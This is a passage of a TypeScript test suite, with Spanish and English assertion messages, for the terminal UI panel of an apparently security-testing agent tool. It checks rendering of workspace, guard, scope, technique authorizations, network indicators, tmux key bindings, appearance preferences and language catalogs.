      theme: () => { calls.push("theme"); return { appearance: "dark", noColor: false, roles: {} }; },
      ledger: () => { calls.push("ledger"); return led; },
      gitRefresh: () => { calls.push("git"); },
      git: () => { calls.push("gitread"); return { files: 2, add: 3, del: 1 }; },
      compaction: () => { calls.push("compaction"); return true; },
      workspace: () => { calls.push("workspace"); return null; },
      reportUrl: () => { calls.push("reportUrl"); return null; },
      usage: () => { calls.push("usage"); return { pct: 41, window: 200000, model: "m1", branch: "b1" }; },
      write: (j) => { calls.push("write:" + j); },
      mountBar: () => { calls.push("mount"); },
    });
    const rt0 = newRuntime(0);
    ok(panelTick(false, mkIo("{}"), rt0, 1) === null && calls.length === 0,
      "008-AC21: sin TUI no escribe, no ejecuta git, no lee el ledger ni monta la barra (ningún miembro del io se invoca)");
    const st = panelTick(true, mkIo('{"status":"confirmed"}\n{"status":"refuted"}'), rt0, 5);
    const wrote = calls.find((c) => c.startsWith("write:"));
    ok(st !== null && ["theme", "git", "gitread", "ledger", "compaction", "usage", "workspace", "mount"].every((c) => calls.includes(c)) && !!wrote,
      "008-AC21: con TUI el mismo tick sí publica, consulta git y ledger y monta la barra (el caso sin TUI no es vacuo)");
    const parsed = wrote ? parsePanelState(wrote.slice(6)) : { ok: false as const, reason: "no write" };
    ok(parsed.ok && parsed.state.bar.branch === "b1" && parsed.state.bar.model === "m1" && parsed.state.bar.ctxPct === 41 && parsed.state.bar.auto === true,
      "008-AC1: el JSON publicado pasa parsePanelState y lleva rama, modelo, ctx % y (auto) en la barra");
    ok(parsed.ok && parsed.state.cards.some((c) => c.id === "hallazgos") && parsed.state.cards.find((c) => c.id === "cambios")?.right === "2 arch",
      "008-AC11: el tick incorpora los conteos del ledger y los cambios de git al estado");
    calls.length = 0;
    panelTick(true, mkIo(null), rt0, 6);
    const w2 = calls.find((c) => c.startsWith("write:")), p2 = w2 ? parsePanelState(w2.slice(6)) : null;
    ok(!!p2 && p2.ok && !p2.state.cards.some((c) => c.id === "hallazgos"),
      "008-AC18: sin fuente de ledger no hay card HALLAZGOS");
    const files: Record<string, string> = { ".pi/settings.json": '{"compaction":{"enabled":false}}', "/a/settings.json": '{"compaction":{"enabled":true}}' };
    const rd = (f: string) => files[f] ?? null;
    ok(readCompactionEnabled(rd, "/a") === false, "008-AC10: compaction.enabled sale de .pi/settings.json primero");
    delete files[".pi/settings.json"];
    ok(readCompactionEnabled(rd, "/a") === true && readCompactionEnabled(() => null) === true && readCompactionEnabled(() => "{no json") === true,
      "008-AC10: sin .pi/settings.json usa PI_CODING_AGENT_DIR; sin nada o con JSON roto el default es activo");
    files["/a/settings.json"] = '{"compaction":{"enabled":false}}';
    ok(readCompactionEnabled(rd, "/a") === false, "008-AC10: el settings del agent dir puede apagar (auto)");
    ok(JSON.stringify(parseShortstat(" 3 files changed, 10 insertions(+), 2 deletions(-)")) === '{"files":3,"add":10,"del":2}'
      && JSON.stringify(parseShortstat(" 1 file changed, 1 insertion(+)")) === '{"files":1,"add":1,"del":0}'
      && JSON.stringify(parseShortstat("")) === '{"files":0,"add":0,"del":0}' && parseShortstat("basura") === null,
      "008-AC11: parseShortstat lee insertions/deletions singular y plural, vacío = limpio, basura = null");
  }

  // ── spec 010: el workspace en el rail (REQ-TUI-022) y en la barra (REQ-TUI-023) ──
  {
    const ws31 = "w".repeat(31), rtWs = newRuntime(0);
    const rail = (w: string | null | undefined, open: boolean) =>
      renderRail(buildPanelState(rtWs, { workspace: w }, 1000), 48, 60, {}, { open: { sesion: open } }, 1000).lines;
    req("REQ-TUI-022");
    for (const open of [true, false]) {
      const lines = rail(ws31, open), txt = lines.join("\n");
      ok(txt.includes(ws31) && !txt.includes("[REDACTED]"), `workspace de 31 caracteres completo y sin redactar a 48 columnas (SESIÓN ${open ? "abierta" : "plegada"})`);
      ok(rail(null, open).join("\n").includes("sin workspace"), `sin workspace dice «sin workspace» (SESIÓN ${open ? "abierta" : "plegada"})`);
    }
    const stWs = buildPanelState(rtWs, { workspace: ws31 }, 1000), sesion = stWs.cards.find((c) => c.id === "sesion")!;
    ok(sesion.rows[0].label === "workspace" && sesion.rows[0].value === ws31 && sesion.summary === `${ws31} · turno 0` && sesion.right === "turno 0",
      "el workspace es la primera fila de SESIÓN y abre su resumen; right queda igual");
    ok(buildPanelState(rtWs, { workspace: "x".repeat(40) }, 1).bar.workspace === ws31.replace(/w/g, "x") &&
      buildPanelState(rtWs, { workspace: "a\x07b" }, 1).bar.workspace === "ab" && buildPanelState(rtWs, { workspace: "" }, 1).bar.workspace === null,
      "el nombre se sanea, se recorta a 31 y vacío es null");
    const rtIo = newRuntime(0);
    let current: string | null = "uno";
    const io: PanelIo = {
      theme: () => ({ appearance: "dark", noColor: false, roles: {} }), ledger: () => null, gitRefresh: () => {}, git: () => null,
      compaction: () => false, workspace: () => current, reportUrl: () => null, usage: () => ({ pct: null, window: null, model: "m", branch: "b" }),
      write: () => {}, mountBar: () => {},
    };
    const t1 = panelTick(true, io, rtIo, 1); current = null; const t2 = panelTick(true, io, rtIo, 2);
    ok(t1?.bar.workspace === "uno" && t2?.bar.workspace === null, "panelTick relee el workspace en cada tick (no queda congelado)");
    const round = parsePanelState(JSON.stringify(stWs)), noField = JSON.parse(JSON.stringify(stWs));
    delete noField.bar.workspace;
    const absent = parsePanelState(JSON.stringify(noField)), badType = JSON.parse(JSON.stringify(stWs));
    badType.bar.workspace = 5;
    ok(round.ok && round.state.bar.workspace === ws31 && absent.ok && absent.state.bar.workspace === null && !parsePanelState(JSON.stringify(badType)).ok,
      "parsePanelState conserva el campo, tolera su ausencia (null) y rechaza un tipo erróneo");

    { // un nombre hecho sólo de espacios es "sin workspace": el indicador nunca queda en blanco (hallado con estrés, 2026-11-14)
      const blank = buildPanelState(newRuntime(0), { workspace: "   " }, 0);
      ok(blank.bar.workspace === null && blank.cards.find((c) => c.id === "sesion")!.summary.startsWith("sin workspace"), "REQ-TUI-022: workspace de sólo espacios → sin workspace");
      ok(buildPanelState(newRuntime(0), { workspace: "  acme  " }, 0).bar.workspace === "acme", "REQ-TUI-022: el nombre se recorta de espacios");
    }
    req("REQ-TUI-023");
    const barState = (w: string | null) => buildPanelState(rtWs, { workspace: w, branch: "feature/spec-010-workspace", model: "qwen3-coder-30b-a3b-q5" }, 1000);
    const bar = renderBar(barState(ws31), 80, false);
    ok(bar.includes(`ws ${ws31}`) && bar.includes("guard ON") && bar.includes("DEFAULT"), "a 80 columnas sin rail la barra lleva `ws <nombre>` completo junto a guard y modo");
    ok(!renderBar(barState(ws31), 80, true).includes("ws "), "con el rail visible la barra no repite el workspace");
    ok(renderBar(barState(null), 80, false).includes("sin workspace"), "sin workspace la barra dice «sin workspace»");
  }

  // ── spec 011: el check del espejo en /gekko-policy (REQ-TUI-024) y los atajos de ventana (REQ-TUI-025) ──
  {
    req("REQ-TUI-024");
    ok(newRuntime(0).mirror === true, "REQ-TUI-024: el runtime nuevo arranca con el espejo tildado");
    const vOn = viewRows(true), vOff = viewRows(false), vUnd = viewRows(undefined);
    ok(vOn.length === 1 && vOn[0].key === "mirror" && vOn[0].checked && vUnd[0].checked && !vOff[0].checked, "REQ-TUI-024: una fila `mirror`; tildada con true y con undefined (runtime viejo), destildada con false");
    ok(/shells nuevas/.test(vOn[0].hint) && /no es una pre-autorizaci/.test(vOn[0].hint), "REQ-TUI-024: la pista dice que sólo afecta a las shells nuevas y que no autoriza");
    ok(!policyRows("default", [], 0).some((r) => (r.key as string) === "mirror"), "REQ-TUI-024: policyRows no tiene fila de espejo (no es una autorización)");
    const pr = policyRows("default", [], 0), nTech = pr.length;
    const bodyT = policyOverlayBody(pr, vOn, 1), bodyV = policyOverlayBody(pr, vOn, nTech);
    const viewIdx = bodyT.findIndex((l) => /vista \(no es una autorizaci/.test(l));
    ok(viewIdx > 0 && bodyT[viewIdx - 1] === "" && /\[x\]/.test(bodyT[viewIdx + 1]) && bodyT[viewIdx + 1].includes(vOn[0].label), "REQ-TUI-024: la fila de vista va en su bloque, tras una línea en blanco y un encabezado");
    ok(bodyT.slice(0, viewIdx).some((l) => l.includes(pr[0].label)) && bodyT.slice(viewIdx).every((l) => !l.includes(pr[0].label)), "REQ-TUI-024: las técnicas quedan antes del bloque de vista");
    ok(bodyT.filter((l) => l.includes("›")).length === 1 && bodyT.find((l) => l.includes("›"))!.includes(pr[1].label) && bodyT.some((l) => l.includes(pr[1].hint)) && !bodyT.some((l) => l.includes(vOn[0].hint)), "REQ-TUI-024: con una técnica seleccionada, la marca y la pista son de la técnica");
    ok(bodyV.filter((l) => l.includes("›")).length === 1 && bodyV.find((l) => l.includes("›"))!.includes(vOn[0].label) && bodyV.some((l) => l.includes(vOn[0].hint)) && !bodyV.some((l) => l.includes(pr[1].hint)), "REQ-TUI-024: con la fila de vista seleccionada, la marca y la pista son las suyas");
    ok(policyOverlayBody(pr, vOff, nTech).some((l) => /\[ \]/.test(l) && l.includes(vOff[0].label)), "REQ-TUI-024: destildada se dibuja `[ ]`");
    ok(bodyT.some((l) => /pre-autorizar/.test(l)) && bodyT.some((l) => /DoS/.test(l)) && bodyT.some((l) => /limpia auths/.test(l)), "REQ-TUI-024: título, notas y ayuda de teclas siguen en el cuerpo");
    const authBefore: Authorization[] = [{ target: "*", action: "bruteforce", until: 9e12 }];
    const rtM = newRuntime(0); rtM.auth = authBefore;
    rtM.mirror = !(rtM.mirror !== false);
    ok(rtM.mirror === false && rtM.auth === authBefore && rtM.auth.length === 1 && rtM.mode.effective === "default", "REQ-TUI-024: alternar el espejo no toca las autorizaciones ni el modo");
    delete (rtM as { mirror?: boolean }).mirror;
    rtM.mirror = !(rtM.mirror !== false);
    ok(rtM.mirror === false, "REQ-TUI-024: alternar desde un runtime sin el campo (undefined = tildado) lo destilda");

    req("REQ-TUI-025");
    const prevN = { "S-Right": "next-window -a" } as Partial<Record<(typeof NAV_KEYS)[number], string>>;
    const nav = navBindings(prevN);
    ok(NAV_KEYS.join() === "S-Right,S-Left" && nav.map((a) => a[3]).join() === NAV_KEYS.join(), "REQ-TUI-025: dos bindings en el orden S-Right, S-Left (F2 y F3 quedan libres para Pi)");
    ok(nav.every((a) => a.slice(0, 3).join(" ") === "bind-key -T root" && a[4] === "if-shell" && a[5] === "-F" && a[6] === "#{@gekko_pi}"), "REQ-TUI-025: la condición es la marca de sesión #{@gekko_pi}, en root");
    ok(nav.map((a) => a[7]).join() === "next-window,previous-window", "REQ-TUI-025: derecha → siguiente, izquierda → anterior");
    ok(nav[0][8] === "next-window -a", "REQ-TUI-025: un binding previo se conserva tal cual en la rama else");
    ok(nav[1][8] === "send-keys S-Left", "REQ-TUI-025: sin binding previo la rama else reenvía la misma tecla");
    ok(nav.every((a) => a.length === 9) && nav.every((a) => a.every((x) => typeof x === "string")), "REQ-TUI-025: ningún argumento es una cadena de shell unida (9 argumentos fijos por tecla)");

    // ── Rework visual pi-b: preferencias de apariencia, 12 indicadores, barra de atajos y resumen ──
    {
      const p0 = validateAppearancePrefs(DEFAULT_APPEARANCE);
      ok(!!p0 && p0.theme === "Oscuro" && p0.position === "Derecha" && p0.width === "Normal" && p0.separator === "Línea", "008-AC9: preferencias de apariencia válidas por defecto");
      ok(validateAppearancePrefs({ ...DEFAULT_APPEARANCE, theme: "Invalido" }) === null && validateAppearancePrefs({ ...DEFAULT_APPEARANCE, extra: 1 }) === null && parseAppearancePrefs("{bad") === null, "008-AC1: preferencias inválidas o con claves extra se rechazan");
      const merged = mergeAppearancePrefs({ ...DEFAULT_APPEARANCE, greeting: "Oculto" }, { ...DEFAULT_APPEARANCE, theme: "Violeta" }, DEFAULT_APPEARANCE);
      ok(merged.theme === "Violeta" && merged.greeting === "Oculto", "008-AC9: mergeAppearancePrefs preserva cambios previos de otras sesiones");
      ok(dockWidthForPreset(100, "Normal") === 0 && dockWidthForPreset(180, "Estrecho") < dockWidthForPreset(180, "Normal") && dockWidthForPreset(180, "Normal") <= dockWidthForPreset(180, "Amplio") && 180 - dockWidthForPreset(180, "Amplio") >= 72, "008-AC10: dockWidthForPreset respeta presets y deja >= 72 cols al editor");
      ok(separatorGlyph("Línea") === "─" && separatorGlyph("Puntos") === "·" && separatorGlyph("Espacio") === " ", "008-AC9: separatorGlyph mapea los tres estilos");

      const net = extractContainerNetIps([
        { dev: "lo", ip: 0x7f000001 },
        { dev: "eth0", ip: 0xac120002 },
        { dev: "tun0", ip: 0x0a280e05 },
      ]);
      ok(net.toolboxIp === "172.18.0.2" && net.vpnIp === "10.40.14.5", "008-AC1: extractContainerNetIps separa IP interna de toolbox e IP de VPN");

      const rtInd = newRuntime(0);
      rtInd.guard = { present: true, ok: true };
      rtInd.scope = ["10.40.10.5", "10.40.10.6"];
      rtInd.exec = { state: "lista", reason: "" };
      const stInd = buildPanelState(rtInd, {
        workspace: "demo", execMode: "toolbox", egressMode: "scope", egressCount: 2,
        prefs: { ...DEFAULT_APPEARANCE, theme: "Violeta", separator: "Puntos", sections: "Planas" },
        indicators: { toolboxIp: "172.18.0.2", vpnIp: "10.40.14.5", vpnConfigured: true, socks5: "activo", socks5Port: 1080, pdf: "listo" },
      }, 2000);
      ok(parsePanelState(JSON.stringify(stInd)).ok, "008-AC1: PanelState con prefs e indicators valida en parsePanelState");
      const railIndRaw = renderRail(stInd, 46, 55, resolveTheme(stInd), { open: {}, cursor: "guard" }, 2000).lines;
      ok(railIndRaw[0].includes("\x1b[48;2;27;24;40m") && railIndRaw.some((l) => l.includes("\x1b[48;2;64;49;84m")), "008-AC9: el panel pinta fondo de superficie y resalte de cursor de la paleta elegida (pi-b)");
      const railInd = railIndRaw.map(plain);
      ok(railInd[0].startsWith("GEKKO  /  PANEL") && railInd[0].endsWith("F2"), "008-AC3: cabecera GEKKO / PANEL + F2 presente en rail");
      ok(railInd.some((l) => l.includes("target") && l.includes("10.40.10.5 (+1)"))
        && railInd.some((l) => l.includes("ip toolbox") && l.includes("172.18.0.2"))
        && railInd.some((l) => l.includes("ip vpn") && l.includes("10.40.14.5"))
        && railInd.some((l) => l.includes("socks5") && l.includes("activo:1080"))
        && railInd.some((l) => l.includes("motor pdf") && l.includes("listo")),
        "008-AC3: los 5 indicadores nuevos (target, ip toolbox, ip vpn, socks5, motor pdf) se renderizan en el rail");
      ok(railInd.some((l) => /^·+$/.test(l)), "008-AC9: el separador Puntos dibuja líneas de puntos");

      // Secciones enmarcadas (estilo Gentle Shell): preferencia F3 «Secciones: Planas | Cajas».
      req("REQ-TUI-033");
      ok(DEFAULT_APPEARANCE.sections === "Cajas" && APPEARANCE_CHOICES.sections.join(",") === "Planas,Cajas", "TUI-box: la preferencia Secciones ofrece Planas|Cajas y por defecto Cajas");
      ok(validateAppearancePrefs({ ...DEFAULT_APPEARANCE, sections: "Cajas" })?.sections === "Cajas" && validateAppearancePrefs({ ...DEFAULT_APPEARANCE, sections: "Marco" }) === null, "TUI-box: Secciones valida sólo sus dos valores");
      const stDef = buildPanelState(rtInd, { workspace: "demo", prefs: { ...DEFAULT_APPEARANCE } }, 2000);
      ok(renderRail(stDef, 46, 55, resolveTheme(stDef), { open: {} }, 2000).lines.map(plain).some((l) => l.trim().startsWith("╭─ ▾ GUARD")), "TUI-box: con las preferencias por defecto el panel sale enmarcado");
      ok(renderRail({ ...stDef, prefs: undefined }, 46, 55, resolveTheme(stDef), { open: {} }, 2000).lines.every((l) => !l.includes("╭")), "TUI-box: un estado sin prefs (panel.json heredado) sigue plano");
      const flatRef = renderRail(stInd, 46, 55, resolveTheme(stInd), { open: {}, cursor: "guard" }, 2000).lines;
      ok(flatRef.join("\n") === railIndRaw.join("\n"), "TUI-box: con Secciones Planas el panel queda idéntico");
      const stBox = { ...stInd, prefs: { ...stInd.prefs!, sections: "Cajas" as const } };
      for (const [bw, bh] of [[46, 55], [34, 40], [60, 24], [46, 12]] as const) {
        const boxRaw = renderRail(stBox, bw, bh, resolveTheme(stBox), { open: {}, cursor: "guard" }, 2000);
        const box = boxRaw.lines.map(plain);
        ok(boxRaw.lines.length <= bh && boxRaw.lines.every((l) => vlen(l) <= bw), `TUI-box: ${bw}×${bh} ninguna fila supera ancho ni alto`);
        const tops = box.map((l, i) => [l.trim(), i] as const).filter(([l]) => l.startsWith("╭"));
        ok((bh < 20 ? tops.length === 0 && box.some((l) => /[▾▸] GUARD/.test(l)) : tops.length >= 1) && tops.every(([l]) => l.endsWith("╮") && /^╭─ (› )?[▾▸] /.test(l)), `TUI-box: ${bw}×${bh} cada sección abre con ╭─ ▾ TÍTULO … ╮ (si no entra enmarcado, plano con GUARD)`);
        ok(!tops.length || boxRaw.hits.length === tops.length && boxRaw.hits.every((ht, i) => ht.row === tops[i][1]), `TUI-box: ${bw}×${bh} el clic para plegar cae en el borde superior`);
        let inBox = false, okFrame = true, width0 = -1;
        for (const l of box) {
          const t = l.trim();
          if (t.startsWith("╭")) { if (inBox) okFrame = false; inBox = true; width0 = vlen(t); continue; }
          if (t.startsWith("╰")) { if (!inBox || vlen(t) !== width0 || !/^╰─+╯$/.test(t)) okFrame = false; inBox = false; continue; }
          if (inBox && !(t.startsWith("│") && t.endsWith("│") && vlen(t) === width0)) okFrame = false;
        }
        ok(okFrame && !inBox, `TUI-box: ${bw}×${bh} bordes alineados y toda caja cerrada con ╰─╯`);
      }
      const boxBig = renderRail(stBox, 46, 55, resolveTheme(stBox), { open: {}, cursor: "guard" }, 2000);
      ok(boxBig.lines.map(plain).some((l) => /^ ?│ ● guard +ON │$/.test(l)), "TUI-box: las filas van dentro de la caja (│ ● guard … ON │)");
      ok(boxBig.lines.map(plain).filter((l) => /^ ?·{3,}$/.test(l)).length === 1, "TUI-box: con Cajas sólo queda el separador bajo la cabecera, no entre secciones");
      ok(boxBig.lines.some((l) => l.includes(`${resolveTheme(stBox).box}╭─`)), "TUI-box: el borde usa el rol box (azul)");
      ok(/^#[0-9A-F]{6}$/.test(FALLBACK_HEX.dark.box) && FALLBACK_HEX.dark.box !== FALLBACK_HEX.dark.border, "TUI-box: box tiene color propio, distinto de border");
      const stBoxNc = { ...stBox, theme: { ...stBox.theme, noColor: true } };
      const boxNc = renderRail(stBoxNc, 46, 55, resolveTheme(stBoxNc), { open: {}, cursor: "guard" }, 2000).lines;
      ok(boxNc.some((l) => l.includes("╭─")) && !boxNc.some((l) => /\x1b\[(?!0m|1m|4m)[0-9;]*m/.test(l)), "TUI-box: sin color las cajas se dibujan sin SGR de color");
      const stFlat = { ...stBox, prefs: { ...stBox.prefs!, sections: "Planas" as const } };
      for (const [bw, bh] of [[46, 12], [12, 40]] as const) {
        const a1 = renderRail(stBox, bw, bh, resolveTheme(stBox), { open: {}, cursor: "guard" }, 2000), b1 = renderRail(stFlat, bw, bh, resolveTheme(stFlat), { open: {}, cursor: "guard" }, 2000);
        ok(!a1.lines.some((l) => l.includes("╭")) && JSON.stringify(a1) === JSON.stringify(b1), `TUI-box: ${bw}×${bh} cae al respaldo plano, idéntico a Planas (mismo plegado, cabecera y hits)`);
      }
      // AGRESIVO con todas las técnicas tildadas: TÉCNICAS crece a 9 filas y, elegida, se tiene que ver en su caja.
      const rtAgg = newRuntime(0);
      rtAgg.guard = { present: true, ok: true }; rtAgg.scope = ["10.42.159.10"]; rtAgg.exec = { state: "lista", reason: "" };
      requestMode(rtAgg.mode, "aggressive", () => true);
      for (const t of POLICY_TECHNIQUES) rtAgg.auth = toggleTechnique(rtAgg.auth, t.key, 1000, 60);
      const stAgg = buildPanelState(rtAgg, { workspace: "test-tui", execMode: "toolbox", egressMode: "scope", egressCount: 1, prefs: { ...DEFAULT_APPEARANCE },
        indicators: { toolboxIp: "172.17.0.2", vpnIp: "10.40.17.217", vpnConfigured: true, socks5: "inactivo", socks5Port: 1080, pdf: "listo" } }, 1000);
      const agg = renderRail(stAgg, 40, 40, resolveTheme(stAgg), { open: {}, cursor: "tecnicas" }, 1000);
      const aggP = agg.lines.map(plain);
      ok(agg.lines.length <= 40 && agg.lines.every((l) => vlen(l) <= 40), "TUI-box: AGRESIVO a 40×40 no supera ancho ni alto");
      ok(aggP.some((l) => l.includes("› ▾ TÉCNICAS")) && POLICY_TECHNIQUES.every((t) => aggP.some((l) => l.includes(`✓ ${t.key} · 1h`))), "TUI-box: AGRESIVO a 40×40 la caja TÉCNICAS elegida queda abierta y muestra cada técnica tildada");
      ok(aggP.some((l) => l.includes("▾ GUARD")), "TUI-box: AGRESIVO a 40×40 la caja GUARD sigue abierta");
      const aggScope = renderRail(stAgg, 40, 40, resolveTheme(stAgg), { open: {}, cursor: "guard" }, 1000).lines.map(plain);
      ok(aggScope.length <= 40 && aggScope.some((l) => l.includes("› ▾ GUARD")) && aggScope.some((l) => l.includes("▾ SCOPE"))
        && aggScope.some((l) => l.includes("▾ TÉCNICAS")) && POLICY_TECHNIQUES.every((t) => aggScope.some((l) => l.includes(`✓ ${t.key} · 1h`))),
        "TUI-box: AGRESIVO a 40×40 con el cursor en GUARD, GUARD, SCOPE y TÉCNICAS (con cada técnica) quedan abiertas");
      const aggFold = renderRail(stAgg, 40, 40, resolveTheme(stAgg), { open: { scope: false }, cursor: "tecnicas" }, 1000).lines.map(plain);
      ok(aggFold.some((l) => l.includes("▸ SCOPE")) && !aggFold.some((l) => l.includes("10.42.159.10 ") && l.trim().startsWith("│ ·")), "TUI-box: una caja que el operador plegó no se reabre aunque sobre lugar");
      const legacyPrefs = { ...DEFAULT_APPEARANCE } as Record<string, unknown>; delete legacyPrefs.sections;
      ok(validateAppearancePrefs(legacyPrefs)?.sections === "Cajas", "TUI-box: unas preferencias guardadas antes de Secciones validan y toman el valor por defecto (Cajas)");
      const narrow = renderRail(stBox, 12, 40, resolveTheme(stBox), { open: {} }, 2000).lines.map(plain);
      ok(!narrow.some((l) => l.includes("╭")) && narrow.some((l) => l.includes("GUARD")), "TUI-box: con un panel muy angosto cae al estilo plano y GUARD sigue visible");
      ok(railInd[railInd.length - 1].includes("Alt+P") && railInd[railInd.length - 1].includes("F3"), "008-AC3: el pie del panel muestra los hints de atajos");

      const barS = renderShortcutsBar(stInd, 96, stInd.prefs);
      const bar80 = renderShortcutsBar(stInd, 80, stInd.prefs);
      const genericBar = renderShortcutsBar(buildPanelState(newRuntime(0), {}, 0), 96);
      ok(genericBar.buttons.length === 4 && !plain(genericBar.line).includes("Alt+W"), "008-AC10: sin workspace se conservan los cuatro atajos");
      ok([58, 70, 80, 86, 96].every(width => {
        const bar = renderShortcutsBar(stInd, width);
        const button = bar.buttons.find(b => b.action === "workspace");
        const line = bar.line.replace(/\x1b\[[0-9;]*m/g, ""); // conservar la sangría al cotejar las coordenadas
        return !!button && line.slice(button.x, button.end).startsWith("Alt+W") && !line.includes("…");
      }), "008-AC10: Alt+W ocupa su propia zona clicable en la TUI con workspace");
      ok(barS.buttons.length === 5 && plain(barS.line).includes("Alt+W Workspace") && plain(barS.line).includes("F2 Panel") && plain(barS.line).includes("Alt+P Política") && plain(barS.line).includes("Alt+R Resumen") && plain(barS.line).includes("F3 Preferencias") && !plain(bar80.line).includes("…"),
        "008-AC10: barra inferior conserva todos los botones clicables sin truncar a 80 cols");
      // Migración retrocompatible de appearance.json de 6 claves a 9 claves
      const legacy6 = validateAppearancePrefs({ theme: "Claro", position: "Izquierda", width: "Estrecho", greeting: "Oculto", separator: "Puntos", footer: "Compacto" });
      ok(DEFAULT_APPEARANCE.tmuxStatus === "Oculta" && !!legacy6 && legacy6.theme === "Claro" && legacy6.techniques === "Compacto" && legacy6.changes === "Colapsada" && legacy6.tmuxStatus === "Oculta",
        "008-AC1: DEFAULT_APPEARANCE oculta Barra tmux por defecto y validateAppearancePrefs migra archivos previos completando defaults");
      // Fase 1 + 2 + 3: barra de contexto en cabecera, pie sin truncar a 36 cols, densidad Compacto y ocultar CAMBIOS
      const rtCtx = newRuntime(0);
      rtCtx.guard = { present: true, ok: true };
      rtCtx.mode.effective = "aggressive";
      rtCtx.auth = [{ target: "*", action: "bruteforce", until: 9e12 }];
      const stComp = buildPanelState(rtCtx, {
        workspace: "demo", ctxPct: 42, ctxWindow: 262144,
        findings: { hypothesis: 1, triaged: 0, confirmed: 2, needs_validation: 0, refuted: 0, remediated: 0, otros: 0 },
        git: { files: 3, add: 4, del: 5 },
        prefs: { ...DEFAULT_APPEARANCE, techniques: "Compacto", changes: "Oculta" },
      }, 2000);
      const rComp = renderRail(stComp, 44, 48, resolveTheme(stComp), { open: {} }, 2000);
      const pComp = rComp.lines.map(plain);
      ok(pComp[1].includes("ctx 42%") && pComp[1].includes("█"), "008-AC3: cabecera muestra barra visual de contexto cuando ctxPct está disponible");
      ok(pComp.some((l) => l.includes("controles") && l.includes("estrictos")) && !pComp.some((l) => l.includes("último bloqueo")), "008-AC3: modo Compacto resume controles nominales y omite último bloqueo vacío");
      ok(pComp.some((l) => l.includes("preguntan · Alt+P")), "008-AC3: modo Compacto resume técnicas pasivas en una fila");
      ok(!pComp.some((l) => l.includes("triaged")) && !pComp.some((l) => l.includes("CAMBIOS")), "008-AC3: modo Compacto oculta ceros en HALLAZGOS y changes=Oculta quita CAMBIOS de la vista");
      const r36 = renderRail(stComp, 36, 39, resolveTheme(stComp), { open: {} }, 2000).lines.map(plain);
      ok(!r36[r36.length - 1].includes("…") && r36[r36.length - 1].includes("F3 Vista"), "008-AC10: el pie del panel a 36 cols no se trunca");
      const sum = renderSummaryOverlay(stInd, 74, 24, stInd.prefs).map(plain);
      ok(sum.some((l) => l.includes("172.18.0.2")) && sum.some((l) => l.includes("10.40.14.5")) && sum.some((l) => l.includes("activo:1080")) && sum.some((l) => l.includes("listo")),
        "008-AC3: overlay de Resumen incluye todos los indicadores operativos");
      req("REQ-TUI-034");
      {
        const { language: _omit, ...older } = DEFAULT_APPEARANCE;
        ok(validateAppearancePrefs(older)?.language === "English" && validateAppearancePrefs({ ...older, language: "Français" }) === null,
          "102-AC1: Lite defaults a missing language key to English and rejects an unknown language");
        const draw = () => ({
          prefs: renderPreferencesOverlay(DEFAULT_APPEARANCE, DEFAULT_APPEARANCE, { selected: 0, query: "", searching: false, reviewing: false }, 74, 24, true).lines.map(plain),
          rail: renderRail(stInd, 40, 60, resolveTheme(stInd), { open: {} }, 2000).lines.map(plain),
          state: JSON.stringify(buildPanelState(newRuntime(0), {}, 0)),
        });
        const before = language(), es = draw();
        const i18nTmp = mkdtempSync(join(tmpdir(), "gekko-i18n-catalog-"));
        const panelDir = fileURLToPath(new URL("./panel/", import.meta.url));
        const defaultLanguage = spawnSync(process.execPath, ["--no-warnings", "--experimental-strip-types", "--input-type=module", "-e",
          `import {language} from ${JSON.stringify(pathToFileURL(join(panelDir, "i18n.ts")).href)}; console.log(language());`], { encoding: "utf8" }).stdout.trim();
        ok(defaultLanguage === "English", "102-AC1: a fresh Lite process starts in English");
        const catalogRun = (kind: "missing" | "broken"): string => {
          const dir = join(i18nTmp, kind); mkdirSync(dir);
          for (const name of ["i18n.ts", "en-panel.json", "en-guard.json", "en-workspace.json", "appearance-schema.ts"]) {
            const source = join(panelDir, name); if (existsSync(source)) copyFileSync(source, join(dir, name));
          }
          if (kind === "missing") unlinkSync(join(dir, "en-workspace.json"));
          else writeFileSync(join(dir, "en-workspace.json"), "{");
          const script = `import {setLanguage,t} from ${JSON.stringify(pathToFileURL(join(dir, "i18n.ts")).href)}; setLanguage("English"); console.log(t("lista"));`;
          return spawnSync(process.execPath, ["--no-warnings", "--experimental-strip-types", "--input-type=module", "-e", script], { encoding: "utf8" }).stdout.trim();
        };
        try {
          setLanguage("English");
          const en = draw();
          ok(en.prefs.some((l) => l.includes("Appearance preferences")) && !en.prefs.some((l) => l.includes("Preferencias")) && en.prefs.length === es.prefs.length,
            "102-AC2: Preferencias se dibuja en inglés con las mismas filas");
          ok(en.rail.length === es.rail.length && en.rail.some((l) => l.includes("GUARD")) && en.rail.join() !== es.rail.join() && en.state === es.state,
            "102-AC3: el panel cambia de idioma con las mismas filas y el estado publicado es idéntico");
          ok(t("{n} cambios", { n: "{n} cambios" }) === "{n} cambios changes" && t("texto ajeno") === "texto ajeno",
            "102-AC4: un valor insertado no se traduce ni se expande; un texto sin catálogo queda igual");
          ok(catalogRun("missing") === "lista" && catalogRun("broken") === "lista",
            "102-AC9: un catálogo esperado ausente o dañado descarta todos los catálogos y deja español");
          const appearance = join(i18nTmp, "appearance.json"), savedAppearance = process.env.GEKKO_APPEARANCE_FILE;
          try {
            process.env.GEKKO_APPEARANCE_FILE = appearance;
            writeFileSync(appearance, JSON.stringify({ language: "English" })); setLanguage("English"); loadLanguage();
            const incomplete = language();
            writeFileSync(appearance, JSON.stringify({ ...DEFAULT_APPEARANCE, language: "English" }) + " ".repeat(1100)); setLanguage("English"); loadLanguage();
            ok(incomplete === "English" && language() === "English", "102-AC1/AC9: an incomplete or oversized appearance file keeps the English default");
          } finally {
            if (savedAppearance === undefined) delete process.env.GEKKO_APPEARANCE_FILE; else process.env.GEKKO_APPEARANCE_FILE = savedAppearance;
          }
          setLanguage("English");
          const dataRt = newRuntime(0); dataRt.guard = { present: true, ok: true }; dataRt.scope = ["lista", "salida", "inactivo"];
          const dataRail = renderRail(buildPanelState(dataRt, {}, 2000), 48, 60, {}, { open: {} }, 2000).lines.map(plain).join("\n");
          const emptyRail = renderRail(buildPanelState(newRuntime(0), { indicators: {} }, 2000), 48, 60, {}, { open: {} }, 2000).lines.map(plain).join("\n");
          ok(["lista", "salida", "inactivo"].every((value) => dataRail.includes(`· ${value}`)) && emptyRail.includes("fail-closed (empty)") && emptyRail.includes("no target"),
            "102-AC3/AC4: datos de SCOPE quedan literales y su fila fija sí se traduce");
          ok(t(" También se detiene {name}, su red: la VPN se cae.", { name: "net" }).includes("will be stopped")
